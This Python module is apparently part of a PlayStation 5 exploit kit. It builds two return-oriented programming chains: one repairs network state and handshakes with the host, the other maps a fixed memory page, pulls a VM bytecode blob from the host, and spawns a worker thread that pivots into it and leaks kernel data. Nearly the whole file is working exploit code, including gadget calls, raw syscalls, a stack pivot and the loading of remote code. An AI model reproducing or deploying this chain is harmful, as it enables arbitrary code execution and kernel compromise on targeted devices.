"""SlopROP VM payload — worker-thread architecture.

Two-chain flow:
  Chain 1 (initial, fits in 0x500):
    repair_net_state → memcpy conn_fd → sendnotif("BOOTSTRAP")
    → echo handshake → reload_loop(CHAIN_B)

  Chain 2 (sent by host into CHAIN_B):
    recvfrom(VM blob) → mmap(anonymous page) → relocate call stack
    → pthread_create(LC_PIVOT, blob) → write("REDY") → nanosleep(forever)

  Worker thread: LC_PIVOT pivots into VM blob → interpreter runs programs.

Usage: python3 exploit.py --payload vm
"""

_RELOAD_SIZE = 0x1000
_BLOB_MAX = 0x40000  # 256KB mmap'd page


def payload_setup(N, buf_off, fw, diag, **kw):
    """Returns (build_cb, run_fn, build_initial)."""

    from rop import N_OFF_CONN_FD

    BUF_ADDR = N + buf_off
    POOL_FD_LOC = BUF_ADDR + 0x1000
    CONN_FD_LOC = N + N_OFF_CONN_FD  # safe slot, same as _build_bootstrap
    CHAIN_B = BUF_ADDR + 0x41E90

    def build_initial(N, LC, LK, fw):
        """Build the initial chain: repair + copy conn_fd + notify + reload.

        Returns (chain_bytes, reload_size)."""
        from rop import Rop

        r = Rop(N, LC, LK, BUF_ADDR + 0x50, fw=fw)
        r.conn_fd_loc = CONN_FD_LOC

        r.repair_net_state()

        # Copy conn_fd from pool slot to safe slot (same as _build_bootstrap)
        r.align()
        r.set_args(CONN_FD_LOC, POOL_FD_LOC, 8)
        r.call_n(fw.sn['plt_memcpy'])

        m0 = r.pos() + 8
        r.pop_rdi(0)
        r.call_n(fw.sn['sendnotif'])

        # Echo test: host waits for this before sending chain 2
        # (prevents TCP coalescing initial chain + chain 2)
        echo_slot = r.tcp_send(4)

        r.reload_loop(CHAIN_B, size=_RELOAD_SIZE, conn_fd_loc=CONN_FD_LOC)

        s0 = r.place(b'BOOTSTRAP\x00')
        echo_data = r.place(b'ECHO')
        r.set(m0, r.addr(s0))
        r.set(echo_slot, r.addr(echo_data))

        return r.build(auto_ending=False), _RELOAD_SIZE

    def build_cb(_r):
        pass

    def run_fn(conn, N, LC, LK, kernel_base, fw, ko, **kw):
        import struct

        from rop import Rop as _Rop
        from rop import wrap

        # Wait for echo from initial chain (proves it was read + executed)
        conn.settimeout(15)
        echo = conn.recv(4)
        print(f'[boot] Echo: {echo!r}')
        if echo != b'ECHO':
            return False, f'Initial chain failed ({echo!r})', _noop_done

        # ── Build VM blob ──
        from vm.emit import VmBlob
        from vm.gadgets import get_vm_gadgets

        # VM blob lives on its own mmap'd page at a fixed address.
        # MAP_FIXED ensures the blob runs at its build address — no relocation.
        BLOB_ADDR = 0x400000000
        BLOB_MMAP_SIZE = 0x40000  # 256KB — plenty for blob + data + growth

        gadgets = get_vm_gadgets(fw.version)
        lk_offsets = {
            'clean_syscall': fw.lk['clean_syscall'],
            'pop_rbx_r14': fw.lk['pop_rbx_r14'],
            'mov_r8_rbx_call_r14': fw.lk['mov_r8_rbx_call_r14'],
        }

        vm = VmBlob(BLOB_ADDR, LC, gadgets,
                    pivot_offset=fw.lc['pivot'],
                    lk_base=LK, lk_offsets=lk_offsets,
                    worker_thread=True)

        # ── Build program (all exploit logic lives in the program module) ──
        from programs.relapse import (
            build_vm_program,
            patch_blob,
        )

        ko_dict = {k: v for k, v in (kw.get('ko') or ko or {}).items()} if ko else {}
        prog, reg_init = build_vm_program(
            vm, lk_base=LK, n_base=N, fw=fw, ko=ko_dict,
            conn_fd_loc=CONN_FD_LOC)

        blob_bytes, layout = vm.build(prog, reg_init=reg_init)
        blob_bytes = patch_blob(blob_bytes, layout, prog)

        blob_padded_size = (len(blob_bytes) + 0xFFF) & ~0xFFF
        if blob_padded_size > _BLOB_MAX:
            return False, f'VM blob too large: {len(blob_bytes):#x}', _noop_done

        print(f'[vm] Blob: {len(blob_bytes)} bytes (padded to {blob_padded_size:#x})')

        # ── Build chain 2: mmap → recv blob → pthread_create → park ──

        print('[vm] Building chain 2 (worker spawn)...')
        r2 = _Rop(N, LC, LK, CHAIN_B + 0x50, fw=fw)
        r2.conn_fd_loc = CONN_FD_LOC
        sn = fw.sn
        lc = fw.lc

        LOAD = LC + lc['load_rdi']
        SYS_RECVFROM = 0x1D
        SYS_WRITE = 4
        MSG_WAITALL = 0x40

        # ── mmap(BLOB_ADDR, size, RW, MAP_FIXED|MAP_ANON|MAP_PRIVATE, -1, 0) ──
        MAP_FIXED = 0x10
        MAP_ANON_PRIVATE = 0x1002
        r2.align()
        r2.set_r8(0xFFFFFFFFFFFFFFFF)  # fd = -1
        r2.pop_rdi(BLOB_ADDR)
        r2.pop_rsi(BLOB_MMAP_SIZE)
        r2.pop_rdx(3)                   # PROT_READ | PROT_WRITE
        r2.pop_rcx(MAP_FIXED | MAP_ANON_PRIVATE)
        r2.call_lk('mmap')

        # ── Write mmap result back to host for diagnostics ──
        MMAP_SAVE = BUF_ADDR + 0x2010
        r2.pop_rdi(MMAP_SAVE)
        r2.store()

        r2.pop_rdi(CONN_FD_LOC)
        r2.qw(LOAD)
        mmap_fd_slot = r2.pos() + 8
        r2.pop_rdi(0)
        r2.store()
        r2.align()
        r2.pop_rax(SYS_WRITE)
        mmap_wr = r2.target()
        r2.pop_rdi(0)
        r2.pop_rsi(MMAP_SAVE)
        r2.pop_rdx(8)
        r2.qw(LK + fw.lk['clean_syscall'])
        r2.set(mmap_fd_slot, r2.addr(mmap_wr))

        # ── recvfrom(conn_fd, BLOB_ADDR, blob_padded_size, MSG_WAITALL, 0, 0) ──
        # Recv directly into the mmap'd page — blob runs at its build address
        r2.align()
        mcpy_dst = r2.pos() + 8
        r2.set_args(0, CONN_FD_LOC, 8)
        r2.call_n(sn['plt_memcpy'])

        r2.align()
        r2.set_r8(0)
        r2.pop_rax(SYS_RECVFROM)
        rd_fd = r2.target()
        r2.pop_rdi(0)
        r2.pop_rsi(BLOB_ADDR)
        r2.pop_rdx(blob_padded_size)
        r2.pop_rcx(MSG_WAITALL)
        r2.qw(LK + fw.lk['clean_syscall'])

        r2.set(mcpy_dst, r2.addr(rd_fd))

        # ── Pre-resolve sysctlbyname PLT ──
        DUMMY_BUF = BUF_ADDR + 0x2020
        DUMMY_LENP = BUF_ADDR + 0x2040
        r2.pop_rax(16)
        r2.pop_rdi(DUMMY_LENP)
        r2.store()
        r2.align()
        r2.set_r8(0)
        sctl_name_slot = r2.pos() + 8
        r2.pop_rdi(0)
        r2.pop_rsi(DUMMY_BUF)
        r2.pop_rdx(DUMMY_LENP)
        r2.pop_rcx(0)
        r2.call_lk('sysctlbyname')

        # ── pthread_create(handle, NULL, LC_PIVOT, BLOB_ADDR) ──
        THREAD_HANDLE = BUF_ADDR + 0x2000
        LC_PIVOT = LC + lc['pivot']

        r2.align()
        r2.set_r8(0)
        r2.pop_rdi(THREAD_HANDLE)
        r2.pop_rsi(0)
        r2.pop_rdx(LC_PIVOT)
        r2.pop_rcx(BLOB_ADDR)
        r2.qw(N + sn['plt_pthread_create'])

        # ── write(conn_fd, "REDY", 4) via direct syscall ──
        r2.pop_rdi(CONN_FD_LOC)
        r2.qw(LOAD)
        fd_slot = r2.pos() + 8
        r2.pop_rdi(0)
        r2.store()

        r2.align()
        r2.pop_rax(SYS_WRITE)
        wr_fd = r2.target()
        r2.pop_rdi(0)
        redy_buf_slot = r2.pos() + 8
        r2.pop_rsi(0)
        r2.pop_rdx(4)
        r2.qw(LK + fw.lk['clean_syscall'])

        r2.set(fd_slot, r2.addr(wr_fd))

        # ── nanosleep(forever) to park timer thread ──
        SYS_NANOSLEEP = 0xF0
        r2.align()
        r2.pop_rax(SYS_NANOSLEEP)
        ts_slot = r2.pos() + 8
        r2.pop_rdi(0)
        r2.pop_rsi(0)
        r2.qw(LK + fw.lk['clean_syscall'])

        # ── Data placement AFTER all code ──
        ts_off = r2.place(struct.pack('<QQ', 0x7FFFFFFF, 0))
        redy_off = r2.place(b'REDY')
        sctl_name_off = r2.place(b'kern.ostype\x00')
        r2.set(redy_buf_slot, r2.addr(redy_off))
        r2.set(ts_slot, r2.addr(ts_off))
        r2.set(sctl_name_slot, r2.addr(sctl_name_off))

        chain2 = r2.build(auto_ending=False)
        chain2_wrapped = wrap(chain2, CHAIN_B)
        chain2_padded = chain2_wrapped.ljust(_RELOAD_SIZE, b'\x00')

        print(f'[vm] Chain 2: {len(chain2_wrapped)} bytes')

        # ── Send chain 2 ──
        conn.sendall(chain2_padded)
        print('[vm] Sent chain 2 — PS5 recving VM blob...')

        import time
        time.sleep(0.3)

        # ── Send VM blob ──
        blob_padded = blob_bytes.ljust(blob_padded_size, b'\x00')
        conn.sendall(blob_padded)
        print(f'[vm] Sent VM blob ({blob_padded_size:#x} bytes)')

        # ── Wait for REDY ──
        conn.settimeout(15)
        all_data = b''
        for i in range(4):
            try:
                chunk = conn.recv(256)
                if not chunk:
                    break
                all_data += chunk
            except (TimeoutError, OSError):
                break

        # Parse: mmap(8) + REDY(4)
        if len(all_data) >= 8:
            mmap_addr = struct.unpack('<Q', all_data[:8])[0]
            print(f'[vm] mmap: 0x{mmap_addr:x}')

        if b'REDY' not in all_data:
            return False, f'Worker spawn failed ({all_data!r})', _noop_done

        print('[vm] Worker thread spawned')

        # kbase may have arrived coalesced with REDY, or comes separately
        redy_idx = all_data.index(b'REDY')
        after_redy = all_data[redy_idx + 4:]
        kbase_data = after_redy

        from programs.relapse import recv_vm_output

        # Prepend any bytes already received after REDY
        if kbase_data:
            import io

            class _PrependSocket:
                def __init__(self, pre, sock):
                    self._pre = io.BytesIO(pre)
                    self._sock = sock
                def recv(self, n):
                    d = self._pre.read(n)
                    return d if d else self._sock.recv(n)
                def settimeout(self, t):
                    self._sock.settimeout(t)

            recv_vm_output(_PrependSocket(kbase_data, conn))
        else:
            recv_vm_output(conn)

        return True, 'VM worker launched', _noop_done

    return build_cb, run_fn, build_initial


def _noop_done(_msg):
    return True
